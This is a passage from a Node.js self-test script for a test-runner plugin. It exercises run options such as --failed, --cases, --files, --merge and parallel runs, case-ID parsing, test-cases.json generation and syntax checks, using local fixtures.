  check("run portEnv: port busy (lock held) → own server on a free port, no wait", own.code === 0 && ownPort && +ownPort !== port && !/waiting/.test(own.out) && existsSync(LOCK), own.all);
  rmSync(LOCK);
  // nobody else running → the configured port (the user asked for that port), lock taken and released
  cfgP.environments.local.server.env = { PORT: String(port) };
  j("runrepo/test.config.port2.json", cfgP);
  const alone = run("core/run.mjs", ["S1", "--only", "api", "--config", "test.config.port2.json"], { cwd: R });
  check("run portEnv: alone → configured port", alone.code === 0 && alone.out.includes(`BASE ${url}`) && !existsSync(LOCK), alone.all);
  // "each": one run per group file, results in W/<file name>/; --files runs one group and keeps the others' results
  const grp = (id, status) => `const fs=require("fs"),p=require("path");const d=p.join(__dirname,p.basename(__filename).replace(/\\.[^.]+$/,""));fs.mkdirSync(d,{recursive:true});fs.writeFileSync(p.join(d,"e2e-results.json"),${JSON.stringify(JSON.stringify({ tests: [{ name: `[${id}] t`, status }] }))});\n`;
  w("runrepo/test-work/S1/e2e-a.cjs", grp("S1-U01", "passed"));
  w("runrepo/test-work/S1/e2e-b.cjs", grp("S1-A01", "passed"));
  j("runrepo/test.config.each.json", { workDir: "test-work", stacks: [{ id: "e2e", dir: ".", server: false, each: "test-work/<scope>/e2e*.cjs", run: "node {file}", results: { "e2e-json": "test-work/<scope>/e2e/e2e-results.json" } }] });
  const eDry = run("core/run.mjs", ["S1", "--config", "test.config.each.json", "--dry"], { cwd: R });
  check("run each --dry: one line per group file", /e2e: \(\.\) node test-work\/S1\/e2e-a\.cjs/.test(eDry.out) && /node test-work\/S1\/e2e-b\.cjs/.test(eDry.out), eDry.all);
  const each = run("core/run.mjs", ["S1", "--config", "test.config.each.json", "--no-report"], { cwd: R });
  const rs = () => (existsSync(path.join(R, "test-work/S1/results.json")) ? readJson(path.join(R, "test-work/S1/results.json")).cases : []);
  const cst = (id) => rs().find((c) => c.id === id)?.status;
  check("run each: every group file run, results collected from W/e2e-*/", each.code === 0 && cst("S1-U01") === "passed" && cst("S1-A01") === "passed", each.all);
  w("runrepo/test-work/S1/e2e-b.cjs", grp("S1-A01", "failed"));
  const one = run("core/run.mjs", ["S1", "--config", "test.config.each.json", "--no-report", "--files", "test-work/S1/e2e-b.cjs"], { cwd: R });
  check("run --files: only that group rerun, the other group's results kept", one.code === 0 && !/e2e-a\.cjs/.test(one.out) && cst("S1-U01") === "passed" && cst("S1-A01") === "failed", one.all);
  w("runrepo/test-work/S1/e2e-b.cjs", "process.exit(0);\n"); // writes nothing: --merge must keep the old results
  run("core/run.mjs", ["S1", "--config", "test.config.each.json", "--no-report", "--files", "test-work/S1/e2e-b.cjs", "--merge"], { cwd: R });
  check("run --merge: results not deleted before the rerun", existsSync(path.join(R, "test-work/S1/e2e-b/e2e-results.json")));
  j("runrepo/test.config.env.json", { workDir: "test-work", stacks: [{ id: "envs", dir: ".", server: false, run: `node -e "require('fs').mkdirSync('out',{recursive:true});require('fs').writeFileSync('out/env.txt',[process.env.BASE_URL,process.env.API_BASE,process.env.VT_ENV,process.env.VT_SCOPE].join('|'))"` }], environments: { local: { baseUrl: url, apiBase: "http://api:1/x" } } });
  run("core/run.mjs", ["S1", "--config", "test.config.env.json", "--no-report"], { cwd: R });
  const envTxt = existsSync(path.join(R, "out/env.txt")) ? readFileSync(path.join(R, "out/env.txt"), "utf8") : "";
  check("run: stacks get BASE_URL / API_BASE / VT_ENV / VT_SCOPE from the environment", envTxt === `${url}|http://api:1/x|local|S1`, envTxt);
  check("run --help: usage, exit 0", (() => { const h = run("core/run.mjs", ["--help"], { cwd: R }); return h.code === 0 && /BASE_URL/.test(h.out); })());

  // --failed / --cases: the kits run only VT_CASES (+ Pre from cases.md), results merged
  const KHEAD = ["ID", "Layer", "Flow", "Pre", "Steps", "Expected", "Source", "Data", "Writes"];
  w("runrepo/test-work/S2/cases.md", ["# Cases — S2", "- Environment: local   ·   Writes data: N", "- Approved by: Tester   ·   Date: 2026-11-30", "",
    table(KHEAD, [["S2-A01", "api", "F1", "", "a", "1", "spec.xlsx › A1", "x", "N"], ["S2-A02", "api", "F1", "S2-A01", "b", "2", "spec.xlsx › A2", "x", "N"], ["S2-A03", "api", "F1", "", "c", "3", "spec.xlsx › A3", "x", "N"]]), ""].join("\n"));
  const kitUrl = pathToFileURL(path.join(PLUGIN, "kit/api-kit.mjs")).href;
  w("runrepo/test-work/S2/api.mjs", [
    `import { createApiRun } from ${JSON.stringify(kitUrl)};`,
    `import { appendFileSync, existsSync } from "node:fs";`,
    `const run = await createApiRun({ out: "test-work/S2/api", baseUrl: "http://127.0.0.1:9" });`,
    `for (const id of ["S2-A01", "S2-A02", "S2-A03"]) await run.tc(id, "t", async ({ expect }) => { appendFileSync("test-work/S2/ran.txt", id + "\\n"); if (id === "S2-A02") expect(existsSync("test-work/S2/fix.txt"), "fixed"); });`,
    `await run.finish();`, ""].join("\n"));
  j("runrepo/test.config.kit.json", { workDir: "test-work", stacks: [{ id: "api", stack: "api", dir: ".", server: false, run: "node test-work/<scope>/api.mjs", results: { "api-json": "test-work/<scope>/api/api-results.json" } }] });
  const ran = () => (existsSync(path.join(R, "test-work/S2/ran.txt")) ? readFileSync(path.join(R, "test-work/S2/ran.txt"), "utf8").trim().split(/\s+/) : []);
  const k = (args) => run("core/run.mjs", ["S2", "--config", "test.config.kit.json", "--no-report", ...args], { cwd: R });
  const s2 = (id) => (existsSync(path.join(R, "test-work/S2/results.json")) ? readJson(path.join(R, "test-work/S2/results.json")).cases : []).find((c) => c.id === id)?.status;
  const k1 = k([]);
  check("run: failing kit cases → the --failed rerun line is printed", ran().length === 3 && s2("S2-A02") === "failed" && /1 case\(s\) did not pass[\s\S]*run\.mjs S2 --config test\.config\.kit\.json --failed/.test(k1.out), k1.all);
  w("runrepo/test-work/S2/fix.txt", "");
  rmSync(path.join(R, "test-work/S2/ran.txt"));
  const kd = k(["--failed", "--dry"]);
  check("run --failed --dry: the cases each run will rerun (+ Pre)", /cases S2-A02,S2-A01/.test(kd.out) && ran().length === 0, kd.all);
  const k2 = k(["--failed"]);
  check("run --failed: only the failed case and its Pre run, results merged", ran().sort().join() === "S2-A01,S2-A02" && s2("S2-A02") === "passed" && s2("S2-A03") === "passed" && k2.code === 0, ran().join() + "\n" + k2.all);
  const k3 = k(["--failed"]);
  check("run --failed: nothing failed → nothing run, exit 0", k3.code === 0 && /nothing to rerun/.test(k3.out), k3.all);
  rmSync(path.join(R, "test-work/S2/ran.txt"));
  k(["--cases", "S2-A03"]);
  check("run --cases: only those cases", ran().join() === "S2-A03" && s2("S2-A01") === "passed", ran().join());
  check("run: --failed with --cases → exit 2", k(["--failed", "--cases", "S2-A01"]).code === 2);

  // runs start together: no server → at once (config parallel: 1 → one after another); portEnv → own server each
  const timed = (id) => `const fs=require("fs"),p=require("path");const d=p.join(__dirname,p.basename(__filename).replace(/\\.[^.]+$/,""));fs.mkdirSync(d,{recursive:true});const t0=Date.now();setTimeout(()=>{fs.writeFileSync(p.join(d,"e2e-results.json"),JSON.stringify({tests:[{name:"[${id}] t",ids:["${id}"],status:"passed",note:t0+"-"+Date.now()}]}));},800);\n`;
  w("runrepo/test-work/S3/e2e-a.cjs", timed("S1-U01"));
  w("runrepo/test-work/S3/e2e-b.cjs", timed("S1-A01"));
  w("runrepo/test-work/S3/cases.md", readFileSync(path.join(R, "test-work/S1/cases.md"), "utf8"));
  const span = (g) => readJson(path.join(R, `test-work/S3/${g}/e2e-results.json`)).tests[0].note.split("-").map(Number);
  const overlap = () => { const [a0, a1] = span("e2e-a"), [b0, b1] = span("e2e-b"); return a0 < b1 && b0 < a1; };
  const eachCfg = { workDir: "test-work", stacks: [{ id: "e2e", dir: ".", server: false, each: "test-work/<scope>/e2e*.cjs", run: "node {file}", results: { "e2e-json": "test-work/<scope>/e2e/e2e-results.json" } }] };
  j("runrepo/test.config.par.json", eachCfg);
  const p1 = run("core/run.mjs", ["S3", "--config", "test.config.par.json", "--no-report"], { cwd: R });
  check("run: no server → the group files run at the same time, outputs printed whole", p1.code === 0 && overlap() && /2 runs start together/.test(p1.out) && /── e2e test-work\/S3\/e2e-a\.cjs/.test(p1.out), p1.all);
  j("runrepo/test.config.seq.json", { ...eachCfg, parallel: 1 });
  const p2 = run("core/run.mjs", ["S3", "--config", "test.config.seq.json", "--no-report"], { cwd: R });
  check("run: config parallel 1 → one after another", p2.code === 0 && !overlap(), p2.all);
  const viaSrv = (id) => `const fs=require("fs"),p=require("path");const d=p.join(__dirname,p.basename(__filename).replace(/\\.[^.]+$/,""));const u=process.env.BASE_URL;fetch(u).then(()=>{fs.mkdirSync(d,{recursive:true});fs.writeFileSync(p.join(d,"e2e-results.json"),JSON.stringify({tests:[{name:"[${id}] t",ids:["${id}"],status:"passed"}]}));console.log("PORT "+new URL(u).port);},()=>process.exit(3));\n`;
  w("runrepo/test-work/S3/e2e-a.cjs", viaSrv("S1-U01"));
  w("runrepo/test-work/S3/e2e-b.cjs", viaSrv("S1-A01"));
  j("runrepo/test.config.parsrv.json", { ...eachCfg, stacks: [{ ...eachCfg.stacks[0], server: true }], environments: { local: { baseUrl: url, server: { start: "node srvp.js", ready: url, portEnv: "PORT", env: { PORT: String(port) } } } } });
  const pd = run("core/run.mjs", ["S3", "--config", "test.config.parsrv.json", "--dry"], { cwd: R });
  check("run --dry: says the runs start together, each its own server", /runs start together, 2 at a time — each its own server/.test(pd.out), pd.all);
  const p3 = run("core/run.mjs", ["S3", "--config", "test.config.parsrv.json", "--no-report"], { cwd: R });
  const ports = [...p3.out.matchAll(/PORT (\d+)/g)].map((m) => m[1]);
  const up = await fetch(url).then(() => true, () => false);
  check("run portEnv: group files together, each its own server (configured port first), all stopped", p3.code === 0 && ports.length === 2 && new Set(ports).size === 2 && ports.includes(String(port)) && !up && !existsSync(LOCK), p3.all);
  const noPort = { ...readJson(path.join(R, "test.config.parsrv.json")) };
  delete noPort.environments.local.server.portEnv;
  noPort.environments.local.server.start = "node srv.js";
  j("runrepo/test.config.parnoport.json", noPort);
  const pn = run("core/run.mjs", ["S3", "--config", "test.config.parnoport.json", "--dry"], { cwd: R });
  check("run: server without portEnv → one after another (one shared port)", /runs one after another/.test(pn.out), pn.all);
}

// ── case IDs (core/case-id.mjs) ───────────────────────────────────────────────
section("case-id");
{
  const { parseCaseId, anchorKind, nextCaseId } = await import(pathToFileURL(path.join(PLUGIN, "core/case-id.mjs")).href);
  check("frame case", JSON.stringify(parseCaseId("TC-AUTH-01-M-03")) === JSON.stringify({ anchor: "AUTH-01-M", n: 3, ui: false }));
  check("api case", parseCaseId("TC-API-ORD-CREATE-02").anchor === "API-ORD-CREATE");
  check("3 digits above 99", parseCaseId("TC-PRICING-105").n === 105);
  check("ui case", JSON.stringify(parseCaseId("TC-AUTH-01-M-UI")) === JSON.stringify({ anchor: "AUTH-01-M", n: null, ui: true }));
  check("old / bad forms", ["X-001", "TC-AUTH", "TC-AUTH-1", "TC-AUTH-0001", "tc-AUTH-01"].every((x) => parseCaseId(x) === null));
  check("anchor chars outside ids.v1 TC are not valid", ["TC-ORDER_LIST-01", "TC-A B-01", "TC-x.y-02"].every((x) => parseCaseId(x) === null));
  check("3 digits below 100 is not valid (TC-X-005)", parseCaseId("TC-X-005") === null);
  const F = new Set(["AUTH-01-M"]);
  check("anchor kinds", anchorKind("AUTH-01-M", F) === "frame" && anchorKind("API-ORD-CREATE", F) === "api" && anchorKind("PRICING", F) === "scope" && anchorKind("AUTH-01-M", null) === "scope");
  check("next number never reuses", nextCaseId("AUTH-01-M", ["TC-AUTH-01-M-01", "TC-AUTH-01-M-03", "TC-AUTH-01-M-UI"]) === "TC-AUTH-01-M-04");
  check("first number", nextCaseId("PRICING", []) === "TC-PRICING-01");
  check("next ignores other anchors and UI tail", nextCaseId("AUTH-01-M", ["TC-AUTH-01-M-UI", "TC-AUTH-01-M-02", "TC-AUTH-01-02-M-09", "TC-AUTH-01-M-105"]) === "TC-AUTH-01-M-106");
  check("next after 99 uses 3 digits", nextCaseId("PRICING", ["TC-PRICING-99"]) === "TC-PRICING-100");
}

// ── test-cases.json (core/test-cases-json.mjs) ────────────────────────────────
section("test-cases-json");
{
  const REPO = "tj";
  const node = (id, kind) => ({ id, kind, status: "official", parent: null, name: id, figma: null, box: { x: 0, y: 0, w: 10, h: 10 } });
  j(`${REPO}/design/design-data.json`, { schemaVersion: 1, project: "demo", generatedAt: "2026-12-02", components: [], screens: [{ code: "AUTH-01-M", name: "Login", scr: "SCR-AUTH-01", source: "build", sections: [], loops: [], size: { w: 390, h: 800 }, image: "AUTH-01-M.png", nodes: [node("AUTH-01-M", "screen")] }] });
  w(`${REPO}/test.config.json`, "{}");
  j(`${REPO}/spec/requirements.json`, { schemaVersion: 1, reqs: [{ id: "REQ-1", title: "Login", module: "auth", acs: [{ id: "AC-1", text: "ok" }] }], nfrs: [] });
  const md = (rows, name, approved = true) => w(`${REPO}/work/${name}`, ["# Cases — auth", "- Flows: flows.md (commit abc)", "- Environment: local   ·   Writes data: Y", approved ? "- Approved by: Tester   ·   Date: 2026-11-03" : "- Approved by: <name>   ·   Date: <YYYY-MM-DD>", "", table(CASE_HEAD, rows), "", "## Not covered", "", table(["Flow ref", "Reason"], [["F9", "out of scope"]]), ""].join("\n"));
  const row = (id, flow, source) => [id, "api", flow, "s", "ok", source, "record R1", "N"];
  const rows = [
    row("TC-AUTH-01-M-01", "Login ok", "SRS 1 AC-1, NFR-9, REQ-1"),
    row("TC-API-ORD-CREATE-01", "Create order", "AC-1 AC-1"),
    row("TC-PRICING-01", "Price", "REQ-1"),
    row("TC-PRICING-02", "Price b", "SRS 2 only"),
  ];
  const outFile = path.join(T, REPO, "test/test-cases.json");
  const casesFile = md(rows, "cases.md");
  let r = run("core/test-cases-json.mjs", [casesFile]);
  const d = existsSync(outFile) ? readJson(outFile) : { cases: [] };
  const by = Object.fromEntries(d.cases.map((c) => [c.id, c]));
  check("tcj: exit 0 and writes the contract path", r.code === 0 && d.schemaVersion === 1, r.all);
  check("tcj: frame case refs = scr, then Source AC/REQ (deduped, NFR ignored)", JSON.stringify(by["TC-AUTH-01-M-01"]?.refs) === JSON.stringify(["SCR-AUTH-01", "AC-1", "REQ-1"]), JSON.stringify(by["TC-AUTH-01-M-01"]));
  check("tcj: api case refs = anchor then Source IDs", JSON.stringify(by["TC-API-ORD-CREATE-01"]?.refs) === JSON.stringify(["API-ORD-CREATE", "AC-1"]), JSON.stringify(by["TC-API-ORD-CREATE-01"]));
  check("tcj: scope case refs = Source IDs; module = scope, title = Flow", JSON.stringify(by["TC-PRICING-01"]?.refs) === JSON.stringify(["REQ-1"]) && by["TC-PRICING-01"].module === "auth" && by["TC-PRICING-01"].title === "Price");
  check("tcj: case without ref is listed, not written, exit 0", /no ref: TC-PRICING-02 — add AC-\/REQ- to Source/.test(r.out) && !by["TC-PRICING-02"]);
  const text = existsSync(outFile) ? readFileSync(outFile, "utf8") : "";
  check("tcj: sorted by id, 2-space JSON, trailing newline", d.cases.map((c) => c.id).join() === d.cases.map((c) => c.id).sort().join() && text.startsWith('{\n  "schemaVersion": 1,') && text.endsWith("}\n"));
  const tr = run("contracts/trace.mjs", ["--root", path.join(T, REPO), "--only", "tc-ref"]);
  const tcRows = tr.out.split("\n").filter((l) => /TC trỏ/.test(l));
  check("tcj: trace tc-ref flags only the API that does not exist in the fixture", tcRows.length === 1 && /API-ORD-CREATE/.test(tcRows[0]), tr.all);
  const rd = run("contracts/ready.mjs", ["auth", "--root", path.join(T, REPO)]);
  check("tcj: ready.mjs reports no TC row for the frame case", !/TC-AUTH-01-M-01/.test(rd.out), rd.all);
  // merge: this scope's entries are rebuilt from cases.md, other modules stay, an id owned by another module is refused
  const cur = readJson(outFile);
  cur.cases.push({ id: "TC-OTHER-01", module: "billing", title: "x", refs: ["REQ-7"] }, { id: "TC-PRICING-01", module: "auth", title: "old", refs: ["REQ-9"] }, { id: "TC-GONE-01", module: "auth", title: "removed from cases.md", refs: ["REQ-9"] });
  j(`${REPO}/test/test-cases.json`, cur);
  r = run("core/test-cases-json.mjs", [casesFile]);
  const d2 = readJson(outFile);
  check("tcj: merge keeps another module's case and replaces the same id", r.code === 0 && d2.cases.some((c) => c.id === "TC-OTHER-01" && c.module === "billing") && d2.cases.filter((c) => c.id === "TC-PRICING-01").length === 1 && d2.cases.find((c) => c.id === "TC-PRICING-01").title === "Price");
  check("tcj: a case removed from cases.md leaves the file (same module)", !d2.cases.some((c) => c.id === "TC-GONE-01"), JSON.stringify(d2.cases.map((c) => c.id)));
  const own = readJson(outFile);
  own.cases.push({ id: "TC-AUTH-01-M-01", module: "billing", title: "other scope", refs: ["REQ-7"] });
  own.cases = own.cases.filter((c) => !(c.id === "TC-AUTH-01-M-01" && c.module === "auth"));
  j(`${REPO}/test/test-cases.json`, own);
  const beforeClash = readFileSync(outFile, "utf8");
  r = run("core/test-cases-json.mjs", [casesFile]);
  check("tcj: id owned by another module → clash lines, exit 1, nothing written", r.code === 1 && /id clash: TC-AUTH-01-M-01 belongs to module billing/.test(r.out + r.err) && readFileSync(outFile, "utf8") === beforeClash, r.all);
  j(`${REPO}/test/test-cases.json`, d2);
  r = run("core/test-cases-json.mjs", [casesFile, "--out", path.join(T, REPO, "sub/dir/tc.json")]);
  check("tcj: --out creates the parent dir", r.code === 0 && existsSync(path.join(T, REPO, "sub/dir/tc.json")), r.all);
  const before = readFileSync(outFile, "utf8");
  r = run("core/test-cases-json.mjs", [md(rows, "pending.md", false)]);
  check("tcj: not approved → one line, exit 1, nothing written", r.code === 1 && r.err.trim() === "cases.md is not approved: approve it before writing test-cases.json" && readFileSync(outFile, "utf8") === before, r.all);
  w(`${REPO}/bad/tc.json`, "{ nope");
  r = run("core/test-cases-json.mjs", [casesFile, "--out", path.join(T, REPO, "bad/tc.json")]);
  check("tcj: malformed existing file → error, exit 1, not overwritten", r.code === 1 && /not a valid test-cases\.json/.test(r.err) && readFileSync(path.join(T, REPO, "bad/tc.json"), "utf8") === "{ nope", r.all);
  j(`${REPO}/contracts.config.json`, { paths: { testCases: "qa/tc.json" } });
  r = run("core/test-cases-json.mjs", [casesFile]);
  check("tcj: default path follows contracts.config.json", r.code === 0 && existsSync(path.join(T, REPO, "qa/tc.json")), r.all);
  r = run("core/test-cases-json.mjs", []);
  check("tcj: no args → exit 2", r.code === 2);
}

// ── node --check every script ─────────────────────────────────────────────────
section("syntax");
for (const dir of ["core", "kit", "hooks"]) {
  for (const f of readdirSync(path.join(PLUGIN, dir)).filter((x) => x.endsWith(".mjs"))) {
    const r = spawnSync(process.execPath, ["--check", path.join(PLUGIN, dir, f)], { encoding: "utf8" });
    check(`node --check ${dir}/${f}`, r.status === 0, r.stderr);
  }
}
check("templates/test.config.json is valid JSON", (() => {
  try {
    return !!readJson(path.join(PLUGIN, "templates/test.config.json")).specPaths;
  } catch {
    return false;
  }
})());

if (!fail) rmSync(T, { recursive: true, force: true });
else console.log(`\nfixtures kept in ${T}`);
console.log(`\n[vuong-test selftest] ${pass} ok, ${fail} failed`);
process.exit(fail ? 1 : 0);
